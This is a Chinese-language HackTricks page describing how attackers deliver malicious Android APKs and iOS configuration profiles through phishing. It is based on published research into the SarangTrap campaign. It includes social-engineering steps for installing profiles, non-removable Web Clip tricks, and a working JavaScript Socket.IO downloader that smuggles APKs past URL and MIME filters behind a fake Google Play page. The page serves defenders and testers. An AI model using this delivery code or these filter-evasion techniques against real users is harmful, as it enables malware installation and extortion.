# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>移动端钓鱼与恶意应用分发（Android 和 iOS）

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> 本页面介绍威胁行为者通过钓鱼（SEO、社会工程、假冒商店、交友应用等）分发**恶意 Android APK**和**iOS 移动配置描述文件**所使用的技术， 等等）。
> 相关内容改编自 Zimperium zLabs 揭露的 SarangTrap 攻击活动（2025 年）以及其他公开研究。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>攻击流程

1. **SEO/钓鱼基础设施**
   * 注册数十个仿冒域名（交友、云端共享、汽车服务……）。  
     – 在 `<title>` 元素中使用本地语言关键词和表情符号，以提高 Google 搜索排名。  
     – 在同一个着陆页上同时托管 *Android（`.apk`）* 和 iOS 安装说明。
2. **第一阶段下载**
   * Android：直接链接到一个*未签名*的 APK 或“第三方商店”APK。  
   * iOS：使用 `itms-services://` 或普通 HTTPS 链接，提供恶意的 **mobileconfig** 描述文件（见下文）。
3. **Android 安装后行为**
   * C2 控制的执行、滥用权限、绕过下载器检测、后台数据收集以及其他安装后恶意行为，请参阅下方专门介绍 Android 恶意软件后渗透的页面。
4. **iOS 投放技术**
   * 单个**移动配置描述文件**可以请求 `PayloadType=com.apple.sharedlicenses`、`com.apple.managedConfiguration` 等，以将设备注册为类似“MDM”的受监管设备。  
   * 社会工程指引：
     1. 打开“设置”➜ *已下载描述文件*。
     2. 连续轻点三次*安装*（钓鱼页面上会提供截图）。  
     3. 信任未签名的描述文件 ➜ 攻击者无需经过 App Store 审核即可获得 *通讯录*和*照片*权限。
5. **iOS Web Clip 载荷（钓鱼应用图标）**
   * `com.apple.webClip.managed` 载荷可以**将钓鱼 URL 固定到主屏幕**，并显示带有品牌标识的图标和标签。
   * Web Clip 可以以**全屏**模式运行（隐藏浏览器界面），还可设置为**不可移除**，迫使受害者删除描述文件才能移除图标。<sup>[[3]](#references)</sup>
6. **网络层**
   * 明文 HTTP，通常使用 80 端口，HOST 标头类似 `api.<phishingdomain>.com`。
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)`（没有 TLS → 容易被发现）。

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Android 恶意软件后渗透

有关安装后 Android 恶意软件的技术手法，例如 C2、滥用无障碍功能、覆盖层、ATS 自动化、分阶段加载 DEX、付费短信和持久化，请参阅：

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>基于 Socket.IO/WebSocket 的 APK 走私 + 伪造 Google Play 页面

攻击者越来越多地使用嵌入在仿冒 Google Play 诱饵页面中的 Socket.IO/WebSocket 通道，取代静态 APK 链接。这种做法会隐藏载荷 URL、绕过 URL/扩展名过滤器，并保留真实的安装体验。<sup>[[2]](#references)[[4]](#references)</sup>

在实际攻击中观察到的典型客户端流程：

<details>
<summary>Socket.IO 伪造 Play 下载器（JavaScript）</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

它为何能绕过简单的防护措施：
- 不会暴露静态 APK URL；载荷由 WebSocket 帧在内存中重构。
- 会拦截直接 .apk 响应的 URL/MIME/扩展名过滤器，可能无法检测到经由 WebSockets/Socket.IO 隧道传输的二进制数据。
- 不会执行 WebSockets 的爬虫和 URL 沙箱无法获取载荷。

另请参阅 WebSocket 技术手法与工具：

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [浪漫的黑暗面：SarangTrap 敲诈活动](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Apple 设备的 Web Clips 载荷设置](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [针对印度尼西亚和越南 Android 用户的银行木马](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
